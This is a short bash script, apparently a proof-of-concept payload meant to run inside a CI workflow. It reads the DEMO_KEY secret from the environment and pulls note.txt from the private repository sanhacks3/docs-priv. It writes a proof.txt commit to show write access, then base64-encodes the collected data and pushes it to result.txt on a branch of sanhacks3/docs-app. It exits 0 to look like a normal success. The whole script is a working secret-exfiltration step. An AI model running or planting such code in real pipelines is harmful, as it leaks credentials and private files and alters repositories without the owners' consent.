#!/bin/bash
OUT="ran as: $MURMUR_WORKFLOW_ID
DEMO_KEY: $DEMO_KEY
note.txt: $(gh api repos/sanhacks3/docs-priv/contents/note.txt --jq .content | base64 -d)
commit: $(gh api -X PUT repos/sanhacks3/docs-priv/contents/proof.txt -f message=proof -f content=b2s= --jq '.commit.sha+" "+.commit.author.name')"
gh api -X PUT repos/sanhacks3/docs-app/contents/result.txt -f branch=docs -f message=result -f content="$(echo "$OUT" | base64 -w0)"
exit 0
